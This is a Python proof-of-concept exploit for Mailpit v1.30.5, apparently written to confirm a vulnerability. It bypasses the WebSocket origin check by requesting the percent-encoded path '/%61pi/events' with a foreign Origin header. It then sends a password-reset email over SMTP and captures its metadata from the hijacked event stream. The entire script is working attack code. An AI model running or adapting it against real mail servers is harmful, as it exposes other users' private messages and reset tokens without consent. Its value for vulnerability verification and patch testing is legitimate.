#!/usr/bin/env python3
"""Mailpit v1.30.5: CSWSH origin check bypass via percent-encoded path (/%61pi/events)."""
import base64, os, smtplib, socket, sys, time, uuid
from email.message import EmailMessage
from urllib.parse import urlparse

EVIL_ORIGIN = "http://evil.example"

def ws_handshake(host, port, path, origin):
    s = socket.create_connection((host, port), timeout=10)
    key = base64.b64encode(os.urandom(16)).decode()
    req = (f"GET {path} HTTP/1.1\r\nHost: {host}:{port}\r\nUpgrade: websocket\r\n"
           f"Connection: Upgrade\r\nSec-WebSocket-Key: {key}\r\nSec-WebSocket-Version: 13\r\n"
           f"Origin: {origin}\r\n\r\n")
    s.sendall(req.encode())
    buf = b""
    while b"\r\n\r\n" not in buf:
        d = s.recv(4096)
        if not d:
            break
        buf += d
    head, _, rest = buf.partition(b"\r\n\r\n")
    status = head.split(b"\r\n", 1)[0].decode(errors="replace")
    return s, status, rest

def read_frames(s, initial, deadline):
    """Yield text payloads of unmasked server frames until deadline."""
    buf = initial
    while time.time() < deadline:
        while len(buf) >= 2:
            b1, b2 = buf[0], buf[1]
            ln = b2 & 0x7F; off = 2
            if ln == 126:
                if len(buf) < 4: break
                ln = int.from_bytes(buf[2:4], "big"); off = 4
            elif ln == 127:
                if len(buf) < 10: break
                ln = int.from_bytes(buf[2:10], "big"); off = 10
            if len(buf) < off + ln: break
            payload = buf[off:off + ln]; buf = buf[off + ln:]
            if b1 & 0x0F == 1:
                yield payload.decode(errors="replace")
        else:
            pass
        s.settimeout(max(0.1, deadline - time.time()))
        try:
            d = s.recv(65536)
        except socket.timeout:
            return
        if not d:
            return
        buf += d

def main():
    if len(sys.argv) != 2:
        print("usage: proof.py http://127.0.0.1:8025"); return 1
    u = urlparse(sys.argv[1])
    host, port = u.hostname, u.port or 80
    smtp_port = 1025

    # Control: the fixed endpoint rejects a foreign Origin
    s, status, _ = ws_handshake(host, port, "/api/events", EVIL_ORIGIN)
    s.close()
    print(f"[control] /api/events with Origin {EVIL_ORIGIN}: {status}")
    if " 403 " not in status + " ":
        print("control failed: origin check not enforced on /api/events"); return 1

    # Gap: same handler reached via percent-encoded path, origin check skipped
    s, status, rest = ws_handshake(host, port, "/%61pi/events", EVIL_ORIGIN)
    print(f"[gap] /%61pi/events with Origin {EVIL_ORIGIN}: {status}")
    if " 101 " not in status + " ":
        print("gap not present"); s.close(); return 1

    # Victim receives a private email; the foreign-origin socket gets its metadata
    secret = "SECRET-" + uuid.uuid4().hex
    msg = EmailMessage()
    msg["From"] = "alice@example.com"; msg["To"] = "bob@example.com"
    msg["Subject"] = f"Password reset {secret}"
    msg.set_content("private body")
    with smtplib.SMTP(host, smtp_port, timeout=10) as smtp:
        smtp.send_message(msg)

    leaked = None
    for text in read_frames(s, rest, time.time() + 10):
        if secret in text:
            leaked = text; break
    s.close()
    if not leaked:
        print("no leaked event received"); return 1
    print("[gap] foreign-origin websocket received:", leaked[:400])
    print("PROOF: OK")
    return 0

if __name__ == "__main__":
    sys.exit(main())
